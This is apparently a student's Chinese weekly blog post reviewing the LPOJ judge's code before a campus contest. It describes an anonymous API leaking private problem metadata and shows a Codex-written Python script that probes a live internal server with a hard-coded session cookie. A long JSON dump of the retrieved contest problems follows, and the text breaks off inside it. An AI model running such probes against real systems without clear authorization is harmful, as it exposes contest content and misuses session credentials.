---
title: "Web_周报_1"
description: "写周报写周报"
pubDate: 2026-12-12
lang: zh
tags: 
  - web
  - Blog
draft: false
comments: true
---

# Gstar_Web_周报_1

感觉比较困难（大虚）

但是还是有一些比较有意思的事情，

## LPOJ code review

因为周四有程序设计新生赛，根据群里面大手子的点拨，决定对新生赛系统进行测试，即```https://github.com/Linzecong/LPOJ/```，原计划部署ARTEX自动渗透。不过时间比较紧张。当时已经是周三晚上，既然系统是开源的不如先进行code review。review 发现有匿名接口泄露私有题目元数据 ```GET /api/problemdata/?auth=2 ```该接口序列化全部 `ProblemData` 字段，因此会暴露题目 ID、标题、权限状态和标签等元数据。但是题目正文无法获取

在LPOJ/Backend/problem/views.py中

```python
class ProblemDataView(viewsets.ModelViewSet):
```

在LPOJ/Backend/problem/serializers.py中

```python
class ProblemDataSerializer(serializers.ModelSerializer):
    class Meta:
        model = ProblemData
        fields = '__all__'
```

在permission.py中

```python
class ManagerOnly(permissions.BasePermission):
    def has_permission(self, request, view):
        if getVisitorPermission(request) == False:
            return False
        if request.method in permissions.SAFE_METHODS:
            return True
```

也就是说参数 ```?auth=2```直接爽吃。

BTW，虽然和反序列化漏洞没关系，但是我还是了解了一下 ==程序把内存对象转成字节流/字符串（序列化），再在可控输入下还原成对象（反序列化），如果还原过程能触发危险方法或篡改对象状态，就能导致 RCE、任意文件读写或权限绕过== 

继续review，为了获取比赛题目正文```/api/contestproblem/?contestid=```和```GET /api/problem/{题目ID}/```接口里面发现对象权限检查允许普通用户读取 `auth=1` 和 `auth=3` 的题目，但是```auth=2```才是private比赛。就此作罢，打算后面在回来搞搞，mark了一处地点。

构造完搬出codex写脚本

```python
import json
from urllib.error import HTTPError, URLError
from urllib.parse import urlencode
from urllib.request import Request, urlopen

host = "http://10.188.2.252:8080"
contest_problem_url = f"{host}/api/contestproblem/"
problem_detail_base = f"{host}/api/problem"

target_contest_id = 170
session_id = "tasacz9cnu9tlpsgus2v5meexipgcgfo"
auth_token = ""  # 若有 Token 可填入，例如 "Token xxx" 或 "Bearer xxx"


def send_probe(url: str, extra_headers: dict | None = None):
    headers = {
        "Accept": "application/json",
        "Cookie": f"sessionid={session_id}",
    }
    if auth_token:
        headers["Authorization"] = auth_token
    if extra_headers:
        headers.update(extra_headers)

    req = Request(url, method="GET", headers=headers)
    try:
        with urlopen(req, timeout=5) as resp:
            raw = resp.read().decode("utf-8", errors="replace")
            try:
                body = json.loads(raw)
            except json.JSONDecodeError:
                body = raw
            return resp.status, body
    except HTTPError as e:
        err_raw = e.read().decode("utf-8", errors="replace") if e.fp else ""
        try:
            err_body = json.loads(err_raw)
        except json.JSONDecodeError:
            err_body = err_raw
        return e.code, err_body
    except URLError as e:
        return None, f"URLError: {e.reason}"


def get_contest_170_problem_ids(limit: int = 100):
    offset = 0
    pids = []
    seen = set()
    while True:
        q = urlencode({"limit": limit, "offset": offset})
        status, payload = send_probe(f"{contest_problem_url}?{q}")
        if status != 200 or not payload:
            break
        rows = payload.get("results", []) if isinstance(payload, dict) else payload
        if not rows:
            break
        for r in rows:
            if r.get("contestid") == target_contest_id:
                pid = r.get("problemid")
                if pid is not None and pid not in seen:
                    seen.add(pid)
                    pids.append(pid)
        if not isinstance(payload, dict) or len(rows) < limit:
            break
        offset += len(rows)
    return pids


def main():
    pids = get_contest_170_problem_ids()
    print(f"Contest {target_contest_id} problemids:", pids)

    # 先对首题（或指定题号如 741）做头/路径对照
    sample_pids = pids[:3] if pids else [741]
    comparison = []
    for pid in sample_pids:
        for label, url, hdrs in [
            ("api_cookie_only", f"{host}/api/problem/{pid}/", {}),
            ("api_with_referer", f"{host}/api/problem/{pid}/", {"Referer": f"{host}/"}),
            ("direct_no_api_prefix", f"{host}/problem/{pid}/", {}),
        ]:
            st, body = send_probe(url, hdrs)
            comparison.append(
                {
                    "problemid": pid,
                    "case": label,
                    "url": url,
                    "status": st,
                    "response": body,
                }
            )

    all_pid_results = []
    for pid in pids:
        st, body = send_probe(f"{problem_detail_base}/{pid}/")
        all_pid_results.append(
            {
                "problemid": pid,
                "status": st,
                "auth": body.get("auth") if isinstance(body, dict) and st == 200 else None,
                "response": body,
            }
        )

    output = {
        "contestid": target_contest_id,
        "comparison": comparison,
        "all_problems": all_pid_results,
    }
    print(json.dumps(output, ensure_ascii=False, indent=2))
    with open("contest_170_authz_probe.json", "w", encoding="utf-8") as f:
        json.dump(output, f, ensure_ascii=False, indent=2)


if __name__ == "__main__":
    main()
```



获取到

```json
{
  "contestid": 170,
  "title": "广东外语外贸大学2026年程序设计新生赛",
  "mapping_count": 15,
  "unique_problem_count": 14,
  "mappings": [
    {
      "id": 1819,
      "contestid": 170,
      "problemid": "731",
      "problemtitle": "我的任课老师是谁",
      "rank": 0
    },
    {
      "id": 1822,
      "contestid": 170,
      "problemid": "734",
      "problemtitle": "寻找 GDUFS",
      "rank": 3
    },
    {
      "id": 1822,
      "contestid": 170,
      "problemid": "734",
      "problemtitle": "寻找 GDUFS",
      "rank": 3
    },
    {
      "id": 1823,
      "contestid": 170,
      "problemid": "735",
      "problemtitle": "小A的魔法食谱之烤制披萨",
      "rank": 4
    },
    {
      "id": 1824,
      "contestid": 170,
      "problemid": "736",
      "problemtitle": "校园灯光节",
      "rank": 5
    },
    {
      "id": 1825,
      "contestid": 170,
      "problemid": "737",
      "problemtitle": "校园魔法展板",
      "rank": 6
    },
    {
      "id": 1826,
      "contestid": 170,
      "problemid": "738",
      "problemtitle": "默契的打卡点",
      "rank": 7
    },
    {
      "id": 1827,
      "contestid": 170,
      "problemid": "739",
      "problemtitle": "特别的奖品分配",
      "rank": 8
    },
    {
      "id": 1828,
      "contestid": 170,
      "problemid": "740",
      "problemtitle": "超高中级的游戏玩家",
      "rank": 9
    },
    {
      "id": 1829,
      "contestid": 170,
      "problemid": "741",
      "problemtitle": "不连续冲刺",
      "rank": 10
    },
    {
      "id": 1830,
      "contestid": 170,
      "problemid": "742",
      "problemtitle": "聪明的傻瓜就是不一样",
      "rank": 11
    },
    {
      "id": 1831,
      "contestid": 170,
      "problemid": "743",
      "problemtitle": "My Soul, Your Beats!",
      "rank": 12
    },
    {
      "id": 1832,
      "contestid": 170,
      "problemid": "744",
      "problemtitle": "魔法师的背包",
      "rank": 13
    },
    {
      "id": 1833,
      "contestid": 170,
      "problemid": "745",
      "problemtitle": "求求你叫我怎么串把",
      "rank": 14
    },
    {
      "id": 1834,
      "contestid": 170,
      "problemid": "746",
      "problemtitle": "余镜",
      "rank": 15
    }
  ],
  "summary": [
    {
      "problemid": "731",
      "status": 200,
      "ok": true,
      "auth": 1
    },
    {
      "problemid": "734",
      "status": 200,
      "ok": true,
      "auth": 1
    },
    {
      "problemid": "735",
      "status": 200,
      "ok": true,
      "auth": 1
    },
    {
      "problemid": "736",
      "status": 200,
      "ok": true,
      "auth": 1
    },
    {
      "problemid": "737",
      "status": 200,
      "ok": true,
      "auth": 1
    },
    {
      "problemid": "738",
      "status": 200,
      "ok": true,
      "auth": 1
    },
    {
      "problemid": "739",
      "status": 200,
      "ok": true,
      "auth": 1
    },
    {
      "problemid": "740",
      "status": 200,
      "ok": true,
      "auth": 1
    },
    {
      "problemid": "741",
      "status": 200,
      "ok": true,
      "auth": 1
    },
    {
      "problemid": "742",
      "status": 200,
      "ok": true,
      "auth": 1
    },
    {
      "problemid": "743",
      "status": 200,
      "ok": true,
      "auth": 1
    },
    {
      "problemid": "744",
      "status": 200,
      "ok": true,
      "auth": 1
    },
    {
      "problemid": "745",
      "status": 200,
      "ok": true,
      "auth": 1
    },
    {
      "problemid": "746",
      "status": 200,
      "ok": true,
      "auth": 1
    }
  ],
  "details": [
    {
      "problemid": "731",
      "url": "http://10.188.2.252:8080/api/problem/731/",
      "status": 200,
      "ok": true,
      "auth": 1,
      "detail": {
        "problem": "731",
        "author": "admin",
        "addtime": "2026-12-10T13:55:18.774596",
        "oj": "LPOJ",
        "title": "我的任课老师是谁",
        "des": "新学期开学第一课，老师点名提问：“同学，你知道自己班的程序设计课任课老师是谁吗？”\n\n不少新生真答不上来。为了方便大家核对，学校把各班与任课老师的对应关系公布如下表：\n\n| 编号 | 班级 | 任课老师 |\n|---|---|---|\n| 1 | 计算机类2601 | 周咏梅 |\n| 2 | 计算机类2602 | 周咏梅 |\n| 3 | 计算机类2603 | 唐明董 |\n| 4 | 计算机类2604 | 唐明董 |\n| 5 | 计算机类2605 | 陈晓梅 |\n| 6 | 计算机类2606 | 陈晓梅 |\n| 7 | 计算机类2607 | 林华 |\n| 8 | 计算机类2608 | 姜思羽 |\n| 9 | 计算机类2609 | 彭碧涛 |\n| 10 | 计算机类2610 | 林华 |\n| 11 | 人工智能2601 | 彭三城 |\n| 12 | 人工智能2602 | 王敏 |\n\n给你一个整数 $k$，若 $1\\le k\\le 12$，输出编号 $k$ 对应班级的任课老师姓名；否则输出 `自学成才`——没有老师安排也能学好，自信一点。",
        "input": "一行包含一个整数 $k$（$1\\le k\\le 100$）。",
        "output": "输出一行，若 $1\\le k\\le 12$，输出对应的任课老师姓名；若 $k>12$，输出 `自学成才`。均不含引号。",
        "sinput": "5|#)10|#)13",
        "soutput": "陈晓梅|#)林华|#)自学成才",
        "source": "广外新生程序设计竞赛",
        "time": 1000,
        "memory": 256,
        "hint": "请严格按照表格中的姓名输出，不要输出额外的字符。",
        "auth": 1,
        "template": "请删除这行"
      }
    },
    {
      "problemid": "734",
      "url": "http://10.188.2.252:8080/api/problem/734/",
      "status": 200,
      "ok": true,
      "auth": 1,
      "detail": {
        "problem": "734",
        "author": "admin",
        "addtime": "2026-12-10T13:55:19.018198",
        "oj": "LPOJ",
        "title": "寻找 GDUFS",
        "des": "小 A 是广东外语外贸大学（GDUFS）的一名新生。一天，他发现了一串由小写英文字母组成的神秘字符串，怀疑其中隐藏着学校的英文缩写 `gdufs`。\n\n小 A 可以从字符串中删除任意数量的字符（也可以不删除），但不能改变剩余字符的相对顺序。\n\n请你判断，是否能够通过上述操作得到字符串 `gdufs`。\n\n例如，字符串 `gooduniversityfs` 中可以依次找到字符 `g`、`d`、`u`、`f`、`s`。这五个字符可以连续出现，也可以不连续出现，但必须按照指定顺序出现。",
        "input": "第一行包含一个整数 $n$（$1\\le n\\le 10^5$），表示字符串的长度。\n\n第二行包含一个长度为 $n$ 的字符串 $S$，仅由小写英文字母组成。",
        "output": "如果能够通过删除字符得到字符串 `gdufs`，输出 `Yes`，否则输出 `No`。",
        "sinput": "10\nagbdcudfes|#)5\ngdfus|#)5\ngdufs|#)4\ngduf",
        "soutput": "Yes|#)No|#)Yes|#)No",
        "source": "广外新生程序设计竞赛",
        "time": 1000,
        "memory": 256,
        "hint": "对于样例 #1，保留字符串中第 2、4、6、8、10 个字符，即可得到 `gdufs`。\n\n对于样例 #2，虽然包含所需的全部字母，但无法按照指定顺序得到 `gdufs`。",
        "auth": 1,
        "template": "请删除这行"
      }
    },
    {
      "problemid": "735",
      "url": "http://10.188.2.252:8080/api/problem/735/",
      "status": 200,
      "ok": true,
      "auth": 1,
      "detail": {
        "problem": "735",
        "author": "admin",
        "addtime": "2026-12-10T13:55:19.109525",
        "oj": "LPOJ",
        "title": "小A的魔法食谱之烤制披萨",
        "des": "小A在魔法食谱上学到了一道名菜——双重魔法披萨。他烤制了一块巨大的圆形披萨，并将其等分成了 $l$ 块，按照顺时针方向从 `0` 到 $l-1$ 编号。\n\n为了让披萨拥有双重魔法，小A叫来了他的朋友小B。他们需要点缀两种不同的魔法浆果：\n\n- 小A负责放草莓。他每次向顺时针方向移动 $a$ 个位置放置一颗草莓，从第 `0` 块开始（即位置`0`, $a$ mod $l$, $2a$ mod $l$, ...），直到他回到一个已经放置过草莓的位置。\n- 小B负责放蓝莓。他每次向顺时针方向移动 $b$ 个位置放置一颗蓝莓，同样从第 `0` 块开始（即位置 `0`, $b$ mod $l$, $2b$ mod $l$, ...），直到他回到一个已经放置过蓝莓的位置。\n\n如果一块披萨上同时有草莓和蓝莓，那么这块披萨就会拥有“双重魔法”，变得极其美味。\n请问，这块披萨上共有多少块拥有“双重魔法”的切片？",
        "input": "第一行包含一个整数 $t$ ($1 \\le t \\le 10^4$)，表示测试用例的数量。\n对于每个测试用例，包含一行三个整数 $l$, $a$, $b$ ($2 \\le l \\le 22, 1 \\le a, b \\le 21$)，分别表示披萨的切片数、小A每次放置草莓的间隔和小B每次放置蓝莓的间隔。",
        "output": "对于每个测试用例，输出一个整数，表示拥有“双重魔法”的切片总数。",
        "sinput": "5\n6 2 3\n10 4 7\n5 1 1\n4 10 21\n15 20 8",
        "soutput": "1\n5\n5\n2\n3",
        "source": "广外新生程序设计竞赛",
        "time": 1000,
        "memory": 256,
        "hint": "### 样例 1\n\n在第一组测试用例中，草莓位于切片 0, 2, 4 上，蓝莓位于切片 0, 3 上。只有切片 0 同时拥有两种浆果。\n\n在第二组测试用例中，小 A 访问的切片是 0, 4, 8, 2, 6。以 7 为步长，小 B 访问的切片是 0, 7, 4, 1, 8, 5, 2, 9, 6, 3。小 A 放置草莓的五个切片上全都同时拥有了两种浆果。\n\n在第四组测试用例中，步长 10 和 21 在模 4 的意义下分别等价于步长 2 和 1。两种浆果都出现在了切片 0 和 2 上。",
        "auth": 1,
        "template": "请删除这行"
      }
    },
    {
      "problemid": "736",
      "url": "http://10.188.2.252:8080/api/problem/736/",
      "status": 200,
      "ok": true,
      "auth": 1,
      "detail": {
        "problem": "736",
        "author": "admin",
        "addtime": "2026-12-10T13:55:19.188119",
        "oj": "LPOJ",
        "title": "校园灯光节",
        "des": "广外即将举办校园灯光节，工作人员准备了 $n$ 盏灯，沿校园道路排成一列。第 $i$ 盏灯的额定亮度为 $a_i$，即该灯点亮后能够达到的亮度。\n\n初始时，所有灯均处于熄灭状态。工作人员可以通过以下两种操作点亮这些灯：\n\n- 单灯模式： 选择一盏尚未点亮的灯，将其点亮，消耗 1 单位电量。\n- 双灯模式： 选择两盏位置相邻且均未点亮的灯。如果这两盏灯的额定亮度之和不小于 $k$，则可以将它们同时点亮，总共消耗 1 单位电量。\n\n灯的位置固定不变，已经点亮的灯不能再次参与任何操作。\n\n请你计算，将所有灯点亮最少需要消耗多少单位电量。",
        "input": "第一行包含两个整数 $n,k$（$1\\le n\\le 2\\times10^5$，$1\\le k\\le 10^9$），分别表示灯的数量和使用双灯模式所要求的最低额定亮度之和。\n\n第二行包含 $n$ 个整数 $a_1,a_2,\\ldots,a_n$（$1\\le a_i\\le 10^9$），表示每盏灯的额定亮度。",
        "output": "输出一个整数，表示点亮所有灯所需消耗的最少电量。",
        "sinput": "6 10\n3 7 4 5 6 8|#)5 8\n4 4 4 4 4|#)4 10\n1 2 3 4|#)5 10\n2 3 8 7 1",
        "soutput": "4|#)3|#)4|#)4",
        "source": "广外新生程序设计竞赛",
        "time": 1000,
        "memory": 256,
        "hint": "对于样例 #1，可以同时点亮第 1、2 盏灯，同时点亮第 4、5 盏灯，再分别点亮第 3 盏灯和第 6 盏灯，共消耗 4 单位电量。\n\n对于样例 #3，任意两盏相邻灯的额定亮度之和都小于 10，因此只能逐盏点亮。",
        "auth": 1,
        "template": "请删除这行"
      }
    },
    {
      "problemid": "737",
      "url": "http://10.188.2.252:8080/api/problem/737/",
      "status": 200,
      "ok": true,
      "auth": 1,
      "detail": {
        "problem": "737",
        "author": "admin",
        "addtime": "2026-12-10T13:55:19.268658",
        "oj": "LPOJ",
        "title": "校园魔法展板",
        "des": "广外校园文化节上展出了一块由 $n$ 行 $m$ 列方形卡片组成的魔法展板，每张卡片上都标有一个整数。行和列均从 1 开始编号。\n\n展板具有一种特殊的旋转功能。每次操作指定一个位置 $(x,y)$，选中以该位置为左上角的 $2\\times2$ 区域。\n\n根据当前选中区域内四张卡片上的数字之和，进行如下操作：\n\n- 如果数字之和为偶数，将该区域顺时针旋转 90 度。\n- 如果数字之和为奇数，将该区域逆时针旋转 90 度。\n\n设旋转前的区域为：\n\n$$\n\\begin{pmatrix}a&b\\\\c&d\\end{pmatrix}\n$$\n\n顺时针旋转和逆时针旋转后的结果分别为：\n\n$$\n\\begin{pmatrix}c&a\\\\d&b\\end{pmatrix},\\qquad\n\\begin{pmatrix}b&d\\\\a&c\\end{pmatrix}.\n$$\n\n每次操作只改变选中区域内卡片的位置，其他卡片保持不变。所有操作按照给定顺序依次执行，后续操作基于前面操作完成后的展板。\n\n请你输出执行完所有操作后的展板。",
        "input": "第一行包含三个整数 $n,m,q$（$2\\le n,m\\le 500$，$1\\le q\\le 10^5$），分别表示展板的行数、列数和操作次数。\n\n接下来 $n$ 行，每行包含 $m$ 个整数 $a_{i,j}$（$0\\le a_{i,j}\\le 10^6$），表示展板的初始状态。\n\n接下来 $q$ 行，每行包含两个整数 $x,y$（$1\\le x<n$，$1\\le y<m$），表示本次操作选中区域的左上角位置。",
        "output": "输出 $n$ 行，每行包含 $m$ 个整数，相邻整数之间用一个空格分隔，表示执行完所有操作后的展板。",
        "sinput": "3 3 2\n1 2 3\n4 5 6\n7 8 9\n1 1\n2 2|#)2 2 1\n1 2\n3 5\n1 1",
        "soutput": "4 1 3\n5 6 9\n7 2 8|#)2 5\n1 3",
        "source": "广外新生程序设计竞赛",
        "time": 1000,
        "memory": 256,
        "hint": "对于样例 #1，第一次操作选中区域内的数字之和为 12，顺时针旋转后得到：\n\n```\n4 1 3\n5 2 6\n7 8 9\n```\n\n第二次操作选中区域内的数字之和为 25，逆时针旋转后得到样例输出。",
        "auth": 1,
        "template": "请删除这行"
      }
    },
    {
      "problemid": "738",
      "url": "http://10.188.2.252:8080/api/problem/738/",
      "status": 200,
      "ok": true,
      "auth": 1,
      "detail": {
        "problem": "738",
        "author": "admin",
        "addtime": "2026-12-10T13:55:19.371895",
        "oj": "LPOJ",
        "title": "默契的打卡点",
        "des": "广外举办了一场校园寻宝活动，在一条笔直的校园道路上设置了 $n$ 个打卡点，从左到右依次编号为 $1,2,\\ldots,n$，相邻两个打卡点之间的距离均为 1。\n\n第 $i$ 个打卡点具有一个幸运值 $a_i$。\n\n活动组织者发现，如果两个不同打卡点的幸运值之差的绝对值，恰好等于这两个打卡点之间的距离，那么它们就组成了一对“默契打卡点”。\n\n具体来说，对于两个打卡点 $i,j$（$i<j$），如果满足：\n\n$$\n|a_i-a_j|=j-i\n$$\n\n则称它们为一对默契打卡点。\n\n请你计算一共有多少对默契打卡点。",
        "input": "第一行包含一个整数 $n$（$2\\le n\\le 2\\times10^5$），表示打卡点的数量。\n\n第二行包含 $n$ 个整数 $a_1,a_2,\\ldots,a_n$（$1\\le a_i\\le 10^5$），表示每个打卡点的幸运值。",
        "output": "输出一个整数，表示默契打卡点的对数。答案可能很大，请使用 64 位整数。",
        "sinput": "5\n3 4 1 6 3|#)4\n5 4 3 2|#)5\n3 3 3 3 3",
        "soutput": "5|#)6|#)0",
        "source": "广外新生程序设计竞赛",
        "time": 1000,
        "memory": 256,
        "hint": "对于样例 #1，满足条件的打卡点共有五对：$(1,2)$、$(1,3)$、$(1,4)$、$(2,4)$、$(3,5)$。",
        "auth": 1,
        "template": "请删除这行"
      }
    },
    {
      "problemid": "739",
      "url": "http://10.188.2.252:8080/api/problem/739/",
      "status": 200,
      "ok": true,
      "auth": 1,
      "detail": {
        "problem": "739",
        "author": "admin",
        "addtime": "2026-12-10T13:55:19.486543",
        "oj": "LPOJ",
        "title": "特别的奖品分配",
        "des": "评测方式：Special Judge（特殊评测）\n\n广外新生程序设计竞赛结束后，组委会准备了 $m$ 份奖品，需要将它们全部分配给 $n$ 名获奖选手，选手依次编号为 $1,2,\\ldots,n$。\n\n为了使奖品分配更有趣，组委会制定了以下规则：\n\n- 每名选手至少获得一份奖品。\n- 相邻两名选手（编号相差 1）获得的奖品数量的奇偶性必须不同。\n- 获得奖品最多的选手与获得奖品最少的选手，其奖品数量之差不能超过 2。\n\n请你设计一种满足上述条件且奖品总数恰好为 $m$ 的分配方案。如果存在多种合法方案，输出任意一种即可；如果不存在合法方案，输出 `-1`。",
        "input": "第一行包含两个整数 $n,m$（$1\\le n\\le 10^5$，$1\\le m\\le 10^9$），分别表示获奖选手人数和奖品总数。",
        "output": "如果存在合法的分配方案，输出一行 $n$ 个正整数 $a_1,a_2,\\ldots,a_n$，其中 $a_i$ 表示第 $i$ 名选手获得的奖品数量，相邻整数之间用一个空格分隔。\n\n如果不存在合法的分配方案，输出 `-1`。",
        "sinput": "5 13|#)4 8|#)4 9|#)3 4|#)5 6",
        "soutput": "3 2 3 2 3|#)1 2 3 2|#)-1|#)1 2 1|#)-1",
        "source": "广外新生程序设计竞赛",
        "time": 1000,
        "memory": 256,
        "hint": "样例 #1 中，所有选手获得的奖品数量之和为 13，相邻选手获得的奖品数量奇偶性不同，最大数量与最小数量之差为 1，满足全部条件。\n\n样例 #2 中，最大数量与最小数量之差为 2，同样满足要求。\n\n样例 #3 中，4 名选手必须恰好有 2 名获得奇数份奖品，另 2 名获得偶数份奖品，因此奖品总数一定为偶数，不可能等于 9。",
        "auth": 1,
        "template": "请删除这行"
      }
    },
    {
      "problemid": "740",
      "url": "http://10.188.2.252:8080/api/problem/740/",
      "status": 200,
      "ok": true,
      "auth": 1,
      "detail": {
        "problem": "740",
        "author": "admin",
        "addtime": "2026-12-10T13:55:19.564591",
        "oj": "LPOJ",
        "title": "超高中级的游戏玩家",
        "des": "评测方式：Special Judge（特殊评测）\n\n在贾巴沃克岛的游戏厅里，七海千秋正在挑战黑白熊设下的终极盲操小游戏。\n\n桌面上整齐地摆放着 $n$ 枚游戏硬币，初始时全部正面朝上。游戏开始前，双方会共同约定一个整数 $k$。\n\n游戏流程如下：\n1. 黑白熊会拉上幕布，在七海千秋完全不知情的情况下，随机挑选恰好 $k$ 枚硬币将其翻转（变为反面朝上）。\n2. 幕布拉开前，七海千秋需要一次性为这 n 枚硬币分别指定以下四种操作之一（用字符 1 到 4 表示）：\n   - 1：放入第一堆（不翻转）\n   - 2：放入第一堆并翻转\n   - 3：放入第二堆（不翻转）\n   - 4：放入第二堆并翻转\n\n操作序列一旦指定便不可更改，随后在黑白熊翻转后的硬币状态上执行。\n\n操作示例：当 $n=5$ 且操作序列为 `12341` 时：\n- 第 1, 2, 5 枚硬币 -> 放入第一堆（其中第 2 枚硬币会被翻转）\n- 第 3, 4 枚硬币 -> 放入第二堆（其中第 4 枚硬币会被翻转）\n\n当且仅当所有操作完成后，第一堆和第二堆中正面朝上的硬币数量相同时，七海千秋获胜（允许其中某一堆的硬币总数为 0）。\n\n作为“超高中级的游戏玩家”，七海千秋早已看穿了这局游戏的底层逻辑——只要关卡本身有解，无论黑白熊在幕布后如何动手脚，她都能凭借绝对的实力确保立于不败之地。现在请你解析这局游戏：若存在确保七海千秋必胜的操作序列，请输出该序列；若这根本是一个设计失误的“无解死局”，则输出 -1。",
        "input": "一行，包含两个整数 $n$ 和 $k$（$1 \\le n \\le 10^4$，$0 \\le k \\le n$）。",
        "output": "如果存在必胜的操作序列，输出一个长度为 $n$ 的字符串（仅包含字符 1、2、3、4）。若存在多种合法方案，输出任意一种即可。\n如果不存在这样的操作序列，输出 -1。",
        "sinput": "2 1",
        "soutput": "14",
        "source": "广外新生程序设计竞赛",
        "time": 1000,
        "memory": 256,
        "hint": "### 样例 1\n\n若黑白熊翻转第 1 枚硬币（变为反面、正面），操作 14 后两堆正面朝上数量均为 0；若翻转第 2 枚硬币（变为正面、反面），操作 14 后两堆正面朝上数量均为 1。无论如何均获胜。",
        "auth": 1,
        "template": "请删除这行"
      }
    },
    {
      "problemid": "741",
      "url": "http://10.188.2.252:8080/api/problem/741/",
      "status": 200,
      "ok": true,
      "auth": 1,
      "detail": {
        "problem": "741",
        "author": "admin",
        "addtime": "2026-12-10T13:55:19.651256",
        "oj": "LPOJ",
        "title": "不连续冲刺",
        "des": "小 Z 正在为新手赛做体能训练。训练场地有 `N` 级台阶，编号为 `1, 2, ..., N`。小 Z 一开始站在第 `0` 级，也就是地面。\n\n每次小 Z 可以选择向上迈 `1` 级或 `2` 级。但是为了保持节奏，他不能连续两次都迈 `2` 级。\n\n请问：小 Z 恰好到达第 `N` 级台阶，共有多少种不同的路线？\n\n两条路线不同，当且仅当存在某一步，两条路线迈过的级数不同。\n\n由于答案可能很大，请输出答案对 $10^9+7$ 取模后的结果。",
        "input": "一行包含一个整数 $N$（$1\\le N\\le 10^6$）。",
        "output": "一行，一个整数，表示方案数对 $10^9+7$ 取模后的结果。",
        "sinput": "1|#)4|#)10",
        "soutput": "1|#)4|#)41",
        "source": "广外新生程序设计竞赛",
        "time": 1000,
        "memory": 256,
        "hint": "### 样例 1\n\n只有一种路线：迈 `1` 级。\n\n### 样例 2\n\n四条合法路线分别为：\n\n- `1+1+1+1`\n- `1+1+2`\n- `1+2+1`\n- `2+1+1`\n\n注意 `2+2` 不合法，因为它连续两次迈了 `2` 级。",
        "auth": 1,
        "template": "请删除这行"
      }
    },
    {
      "problemid": "742",
      "url": "http://10.188.2.252:8080/api/problem/742/",
      "status": 200,
      "ok": true,
      "auth": 1,
      "detail": {
        "problem": "742",
        "author": "admin",
        "addtime": "2026-12-10T13:55:19.735597",
        "oj": "LPOJ",
        "title": "聪明的傻瓜就是不一样",
        "des": "z 是个天资聪颖的孩子，他的梦想是成为世界上最聪明的人。为此，他想拜附近最有威望的数学家（端木）为师。\n\n端木为了判断他的资质，给他出了一个难题。端木拿出三根柱子 `A`、`B`、`C`，在 `A` 柱上从下到上叠放着 $n$ 个大小各不相同的圆盘（小的在上，大的在下）。端木要求 z 把全部圆盘搬到 `C` 柱，搬运时必须遵守三条规则：\n\n1. 一次只能搬动最上面的一个圆盘；\n2. 大盘不能叠在小盘之上；\n3. 可以借助 `B` 柱。\n\n这就是著名的汉诺塔。众所周知，最少需要 $2^n - 1$ 步才能完成。\n\n端木没有让 z 写出全部步骤，而是问了一个更刁钻的问题：按照标准递归方案搬运时，第 $k$ 步搬动的是哪个圆盘、从哪根柱子搬到哪根柱子？\n\n标准递归方案是唯一确定的：要把 `n` 个盘从 `A` 搬到 `C`，先递归地把上面 `n-1` 个盘从 `A` 搬到 `B`（借助 `C`），再把最大的盘从 `A` 搬到 `C`，最后递归地把 `n-1` 个盘从 `B` 搬到 `C`（借助 `A`）。\n\n如果你是 z，你能回答端木的问题吗？",
        "input": "一行两个整数 $n$ 和 $k$，用一个空格隔开。$n$ 表示圆盘个数，$k$ 表示询问的是第几步。保证 $1 \\le n \\le 60$，$1 \\le k \\le 2^n - 1$。\n\n对于 30% 的数据，$n\\le 10$。",
        "output": "一行输出三个内容，用一个空格隔开：第 $k$ 步搬动的圆盘编号（最小的盘为 1 号，最大的为 $n$ 号）、源柱字母、目标柱字母。",
        "sinput": "3 4",
        "soutput": "3 A C",
        "source": "广外新生程序设计竞赛",
        "time": 1000,
        "memory": 256,
        "hint": "无",
        "auth": 1,
        "template": "请删除这行"
      }
    },
    {
      "problemid": "743",
      "url": "http://10.188.2.252:8080/api/problem/743/",
      "status": 200,
      "ok": true,
      "auth": 1,
      "detail": {
        "problem": "743",
        "author": "admin",
        "addtime": "2026-12-10T13:55:19.823456",
        "oj": "LPOJ",
        "title": "My Soul, Your Beats!",
        "des": "在微风轻拂的青春学园GDUFS里，每个人的心声（Soul）都会化作温暖发光的音符，而伙伴间的默契回应则是串联起它们的节拍（Beat）。傍晚的音乐教室里，小奏和朋友们围坐在钢琴旁，准备共同谱写乐章。钢琴上从左到右排列着 1 到 $n$ 号共 $n$ 个发光的琴键，初始时第 $i$ 个琴键上的心声能量值为 $a_i$。\n\n在正式奏响旋律前，大家会依次进行 $q$ 次调试操作，每次操作为以下四种之一：\n1. 1 $i$ $x$（点亮心声 · Soul） ：将当前第 $i$ 个琴键上的能量值调整为 $x$；\n2. 2     （镜像倾听 · Echo）：让整段旋律反向流淌，将当前 1 到 $n$ 号琴键上的能量顺序完全颠倒（第 1 个与第 $n$ 个互换，第 2 个与第 $n - 1$ 个互换，以此类推）；\n3. 3 $k$  （传递节拍 · Beat） ：让所有琴键上的能量沿着琴键序列向右循环移动 $k$ 个位置（每次右移一个位置时，最右侧的能量绕回最左侧；重复此操作 $k$ 次）；\n4. 4 $i$   （聆听共鸣 · Listen) ：记录并输出当前第 $i$ 个琴键上的能量值。",
        "input": "第一行包含两个整数 $n$ 和 $q$（$1 \\le n, q \\le 2\\times 10^5$）。\n第二行包含 $n$ 个整数 $a_1, a_2, ..., a_n$（$0 \\le a_i \\le 10^9$），表示初始各琴键上的能量值。\n接下来 $q$ 行，每行表示一次操作，格式如题目描述所示。保证 $1 \\le i \\le n$，$0 \\le x, k \\le 10^9$，且至少存在一次 4 号查询操作。",
        "output": "对于每次 4 $i$ 操作，输出一行一个整数，表示当前第 $i$ 个琴键上的能量值。",
        "sinput": "4 6\n10 20 30 40\n3 1\n2\n1 2 99\n3 2\n4 1\n4 4",
        "soutput": "10\n99",
        "source": "广外新生程序设计竞赛",
        "time": 1000,
        "memory": 256,
        "hint": "### 样例 1\n\n- 初始能量序列：[10, 20, 30, 40]\n- 3 1（右移 1 位）：[40, 10, 20, 30]\n- 2（镜像颠倒）：[30, 20, 10, 40]\n- 1 2 99（第 2 位改为 99）：[30, 99, 10, 40]\n- 3 2（右移 2 位）：[10, 40, 30, 99]\n- 查询第 1 位为 10，第 4 位为 99。",
        "auth": 1,
        "template": "请删除这行"
      }
    },
    {
      "problemid": "744",
      "url": "http://10.188.2.252:8080/api/problem/744/",
      "status": 200,
      "ok": true,
      "auth": 1,
      "detail": {
        "problem": "744",
        "author": "admin",
        "addtime": "2026-12-10T13:55:19.905689",
        "oj": "LPOJ",
        "title": "魔法师的背包",
